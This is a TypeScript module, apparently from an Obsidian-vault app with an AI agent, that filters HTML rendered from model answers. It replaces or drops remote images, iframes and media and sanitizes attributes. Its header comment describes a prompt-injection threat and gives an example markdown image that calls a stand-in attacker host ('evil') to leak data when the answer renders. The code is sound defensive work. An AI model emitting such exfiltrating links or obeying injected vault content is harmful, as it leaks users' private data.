// Extra filter for note HTML rendered from model output (agent answers).
//
// The note sanitizer allows remote images, iframes, video and audio, which is
// fine for vault notes but not for model output: prompt-injected vault content
// could make the model emit `![](https://evil/?q=<data>)` and the browser would
// send the data out as soon as the answer renders. Here every resource load that
// is not an asset of this vault is replaced by a plain external link (http/https
// only) or dropped. Runs on hast only (no DOM), after `sanitizeRenderedHtml`.
import rehypeParse from "rehype-parse";
import rehypeStringify from "rehype-stringify";
import { unified } from "unified";
import { assetHref } from "@/lib/obsidian/url";
import { sanitizeInlineStyle } from "@/lib/agent/inline-style";

export { sanitizeInlineStyle };

interface HastNode {
  type: string;
  tagName?: string;
  value?: string;
  properties?: Record<string, unknown>;
  children?: HastNode[];
}

const MEDIA = new Set(["img", "iframe", "video", "audio", "picture"]);
const SOURCES = new Set(["source", "track"]);

const isHttp = (url: string) => /^https?:\/\//i.test(url);

function srcOf(node: HastNode): string | null {
  const src = node.properties?.src;
  return typeof src === "string" ? src : null;
}

/** All `src` values of the element and its <source>/<track>/<img> descendants. */
function collectSrcs(node: HastNode, out: string[] = []): string[] {
  const src = srcOf(node);
  if (src !== null) out.push(src);
  node.children?.forEach((c) => {
    if (c.type === "element" && (SOURCES.has(c.tagName!) || c.tagName === "img")) collectSrcs(c, out);
  });
  return out;
}

function label(node: HastNode, url: string): string {
  const { alt, title } = node.properties ?? {};
  if (typeof alt === "string" && alt) return alt;
  if (typeof title === "string" && title) return title;
  return url;
}

function externalLink(url: string, text: string): HastNode {
  return {
    type: "element",
    tagName: "a",
    properties: { href: url, target: "_blank", rel: ["noopener", "noreferrer"] },
    children: [{ type: "text", value: text }],
  };
}

function stripUnsafeAttrs(node: HastNode) {
  const p = node.properties;
  if (!p) return;
  delete p.poster;
  delete p.srcSet;
  if (typeof p.style === "string") {
    const kept = sanitizeInlineStyle(p.style);
    if (kept === null) delete p.style;
    else p.style = kept;
  }
}

/** Filters note HTML rendered from an agent answer; see the module comment. */
export function filterChatHtml(html: string, vault: string): string {
  const assetPrefix = assetHref(vault, "");
  const local = (url: string) => url.startsWith(assetPrefix);

  const walk = (parent: HastNode) => {
    if (!parent.children) return;
    const next: HastNode[] = [];
    for (const node of parent.children) {
      if (node.type !== "element") {
        next.push(node);
        continue;
      }
      stripUnsafeAttrs(node);
      const tag = node.tagName!;
      if (MEDIA.has(tag) || SOURCES.has(tag)) {
        const srcs = collectSrcs(node);
        const remote = srcs.find((s) => !local(s));
        if (remote !== undefined || (srcs.length === 0 && tag !== "picture")) {
          if (remote !== undefined && isHttp(remote)) next.push(externalLink(remote, label(node, remote)));
          continue;
        }
      } else if (tag === "a") {
        const href = node.properties?.href;
        if (typeof href === "string" && isHttp(href)) {
          node.properties!.target = "_blank";
          node.properties!.rel = ["noopener", "noreferrer"];
        }
      }
      walk(node);
      next.push(node);
    }
    parent.children = next;
  };

  const processor = unified()
    .use(rehypeParse, { fragment: true })
    .use(() => (tree: HastNode) => walk(tree))
    .use(rehypeStringify);
  return String(processor.processSync(html));
}
